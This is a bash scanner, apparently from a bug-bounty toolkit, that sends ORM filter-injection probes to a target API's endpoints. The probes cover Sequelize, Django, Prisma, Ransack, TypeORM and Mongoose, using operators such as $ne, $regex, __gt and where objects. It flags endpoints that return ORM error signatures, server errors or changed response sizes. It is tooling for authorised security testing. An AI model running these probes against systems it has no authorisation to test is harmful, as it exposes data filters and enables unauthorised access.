#!/usr/bin/env bash
set -euo pipefail

usage() {
    cat <<EOF
Usage: $(basename "$0") <target> <output_dir> [endpoints_file]

Detect ORM filter/search parameter injection vectors (Sequelize, Django, Prisma, Ransack, TypeORM, Mongoose).

Arguments:
  target          Base URL of the target (e.g., https://example.com)
  output_dir      Directory for output files
  endpoints_file  File with endpoint paths to test (one per line); uses BB_ENDPOINTS_FILE if omitted

Environment variables:
  BB_TOKEN_USER       Bearer token for authenticated requests
  BB_ENDPOINTS_FILE   Path to endpoints file

Exit codes:
  0  Success
  1  General error
  3  Rate limited
  4  Tool crash
  5  Fatal error
EOF
    exit 1
}

[[ $# -lt 2 ]] && usage

TARGET="${1%/}"
OUTPUT_DIR="$2"
ENDPOINTS_FILE="${3:-${BB_ENDPOINTS_FILE:-}}"

for tool in curl jq; do
    if ! command -v "$tool" &>/dev/null; then
        echo "[FATAL] Required tool not found: $tool" >&2
        exit 5
    fi
done

mkdir -p "$OUTPUT_DIR"

TOKEN_USER="${BB_TOKEN_USER:-}"
TIMESTAMP=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
AUTH_ARGS=()
[[ -n "$TOKEN_USER" ]] && AUTH_ARGS+=(-H "Authorization: Bearer $TOKEN_USER")

# ── endpoint list ─────────────────────────────────────────────────────────────
ENDPOINTS=()
if [[ -n "$ENDPOINTS_FILE" && -f "$ENDPOINTS_FILE" ]]; then
    while IFS= read -r line; do
        [[ -z "$line" || "$line" =~ ^# ]] && continue
        ENDPOINTS+=("$line")
    done < "$ENDPOINTS_FILE"
fi

if [[ ${#ENDPOINTS[@]} -eq 0 ]]; then
    echo "[WARN] No endpoints file — using default probe paths." >&2
    ENDPOINTS=(
        "/api/users"
        "/api/posts"
        "/api/items"
        "/api/products"
        "/api/orders"
        "/api/search"
        "/api/reports"
        "/api/logs"
        "/api/v1/users"
        "/api/v1/items"
    )
fi

# ── ORM filter payloads (param_name → values list) ───────────────────────────
# Format: "orm_name|description|param_name|value"
ORM_TESTS=(
    "sequelize|Sequelize filter[id][gt]|filter[id][gt]|0"
    "sequelize|Sequelize filter[id][gte]|filter[id][gte]|0"
    "sequelize|Sequelize filter[id][ne]|filter[id][ne]|-999"
    "sequelize|Sequelize filter[id][like]|filter[id][like]|%"
    "django_orm|Django id__gt|id__gt|0"
    "django_orm|Django id__gte|id__gte|1"
    "django_orm|Django id__lt|id__lt|99999"
    "django_orm|Django id__icontains|id__icontains|a"
    "django_orm|Django id__in|id__in|1,2,3"
    "prisma|Prisma where {id: {gt: 0}}|where|{\"id\":{\"gt\":0}}"
    "prisma|Prisma where {id: {gte: 0}}|where|{\"id\":{\"gte\":0}}"
    "prisma|Prisma where {id: {not: null}}|where|{\"id\":{\"not\":null}}"
    "ransack|Ransack q[id_gt]|q[id_gt]|0"
    "ransack|Ransack q[id_gteq]|q[id_gteq]|1"
    "ransack|Ransack q[id_lt]|q[id_lt]|99999"
    "ransack|Ransack q[s] sort|q[s]|id asc"
    "typeorm|TypeORM id.gt|id.gt|0"
    "typeorm|TypeORM id.gte|id.gte|1"
    "typeorm|TypeORM id.lt|id.lt|99999"
    "mongoose|Mongoose id[\$gt]|id[\$gt]|0"
    "mongoose|Mongoose id[\$gte]|id[\$gte]|0"
    "mongoose|Mongoose id[\$ne]|id[\$ne]|-999"
    "mongoose|Mongoose id[\$regex]|id[\$regex]|.*"
)

# ORM error signatures for detection in response
ORM_SIGNATURES=(
    "sequelize"
    "SequelizeValidationError"
    "SequelizeDatabaseError"
    "QueryError"
    "django.db"
    "OperationalError"
    "ProgrammingError"
    "Prisma"
    "PrismaClientKnownRequestError"
    "ActiveRecord"
    "RecordNotFound"
    "Ransack"
    "Mongoid"
    "MongoError"
    "TypeORM"
    "QueryBuilder"
    "SQLSTATE"
)

# ── main testing loop ─────────────────────────────────────────────────────────
ENDPOINT_RESULTS=()

for ep in "${ENDPOINTS[@]}"; do
    if [[ "$ep" =~ ^https?:// ]]; then
        full_url="$ep"
    else
        full_url="${TARGET}${ep}"
    fi

    echo "[*] Testing ORM filters on: $full_url"

    # Baseline
    BASELINE_TMP=$(mktemp)
    BASELINE_CODE=$(curl -sk -o "$BASELINE_TMP" -w "%{http_code}" \
        --max-time 15 "${AUTH_ARGS[@]}" "$full_url" 2>/dev/null || echo "0")
    BASELINE_BODY=$(cat "$BASELINE_TMP")
    BASELINE_LEN=$(wc -c < "$BASELINE_TMP" || echo "0")
    rm -f "$BASELINE_TMP"

    ORM_TEST_RESULTS=()
    EP_INTERESTING="false"

    for test_def in "${ORM_TESTS[@]}"; do
        IFS='|' read -r orm_name description param value <<< "$test_def"

        # Build URL with query param
        if [[ "$full_url" == *"?"* ]]; then
            test_url="${full_url}&${param}=${value}"
        else
            test_url="${full_url}?${param}=${value}"
        fi

        RESP_TMP=$(mktemp)
        http_code=$(curl -sk -o "$RESP_TMP" -w "%{http_code}" \
            --max-time 15 "${AUTH_ARGS[@]}" "$test_url" 2>/dev/null || echo "0")
        body=$(cat "$RESP_TMP")
        resp_len=$(wc -c < "$RESP_TMP" || echo "0")
        rm -f "$RESP_TMP"

        # Check for ORM error signatures
        orm_error_detected="false"
        orm_error_match=""
        for sig in "${ORM_SIGNATURES[@]}"; do
            if echo "$body" | grep -qi "$sig" 2>/dev/null; then
                orm_error_detected="true"
                orm_error_match="$sig"
                break
            fi
        done

        # Interesting if: 200 with data (implies filter executed),
        # or error reveals ORM, or response size changed significantly
        interesting="false"
        finding=""

        size_diff=$(( resp_len - BASELINE_LEN ))
        [[ "$size_diff" -lt 0 ]] && size_diff=$(( -size_diff ))

        if [[ "$orm_error_detected" == "true" ]]; then
            interesting="true"
            finding="ORM error signature found: '$orm_error_match' — likely injection point"
            EP_INTERESTING="true"
        fi

        if [[ "$http_code" =~ ^2 && "$BASELINE_CODE" =~ ^2 && "$size_diff" -gt 50 ]]; then
            interesting="true"
            finding="${finding:+$finding; }Response size changed by ${size_diff} bytes — filter may be evaluated"
            EP_INTERESTING="true"
        fi

        if [[ "$http_code" == "500" ]]; then
            interesting="true"
            finding="${finding:+$finding; }Internal server error — possible ORM exception"
            EP_INTERESTING="true"
        fi

        if [[ "$http_code" == "429" ]]; then
            echo "[WARN] Rate limited — sleeping 5s..." >&2
            sleep 5
        fi

        if [[ "$interesting" == "true" ]]; then
            ORM_TEST_RESULTS+=("$(jq -n \
                --arg orm "$orm_name" \
                --arg description "$description" \
                --arg param "$param" \
                --arg value "$value" \
                --arg url "$test_url" \
                --arg status "$http_code" \
                --arg resp_len "$resp_len" \
                --arg baseline_len "$BASELINE_LEN" \
                --argjson orm_error "$orm_error_detected" \
                --arg orm_error_match "$orm_error_match" \
                --arg finding "$finding" \
                '{
                    orm: $orm,
                    description: $description,
                    parameter: $param,
                    value: $value,
                    url: $url,
                    status: $status,
                    response_size: ($resp_len | tonumber),
                    baseline_size: ($baseline_len | tonumber),
                    orm_error_in_response: $orm_error,
                    orm_error_signature: $orm_error_match,
                    finding: $finding
                }')")
        fi

        sleep 0.3
    done

    ORM_JSON=$(printf '%s\n' "${ORM_TEST_RESULTS[@]:-}" | jq -s '.' 2>/dev/null || echo '[]')

    ENDPOINT_RESULTS+=("$(jq -n \
        --arg endpoint "$ep" \
        --arg url "$full_url" \
        --arg baseline_status "$BASELINE_CODE" \
        --arg baseline_len "$BASELINE_LEN" \
        --argjson interesting "$EP_INTERESTING" \
        --argjson findings "$ORM_JSON" \
        '{
            endpoint: $endpoint,
            url: $url,
            baseline_status: $baseline_status,
            baseline_size: ($baseline_len | tonumber),
            interesting: $interesting,
            findings: $findings
        }')")
done

RESULTS_JSON=$(printf '%s\n' "${ENDPOINT_RESULTS[@]:-}" | jq -s '.' 2>/dev/null || echo '[]')
INTERESTING_COUNT=$(echo "$RESULTS_JSON" | jq '[.[] | select(.interesting == true)] | length')

OUTPUT_FILE="$OUTPUT_DIR/orm_filter_results.json"
jq -n \
    --arg target "$TARGET" \
    --arg timestamp "$TIMESTAMP" \
    --argjson results "$RESULTS_JSON" \
    --argjson interesting_count "$INTERESTING_COUNT" \
    '{
        target: $target,
        timestamp: $timestamp,
        summary: {
            endpoints_tested: ($results | length),
            interesting_endpoints: $interesting_count,
            orm_tests_per_endpoint: 23
        },
        interesting_findings: ($results | map(select(.interesting == true))),
        all_results: $results
    }' > "$OUTPUT_FILE"

echo "[+] ORM filter detection results saved to $OUTPUT_FILE"
echo "[+] Interesting endpoints: $INTERESTING_COUNT"
exit 0
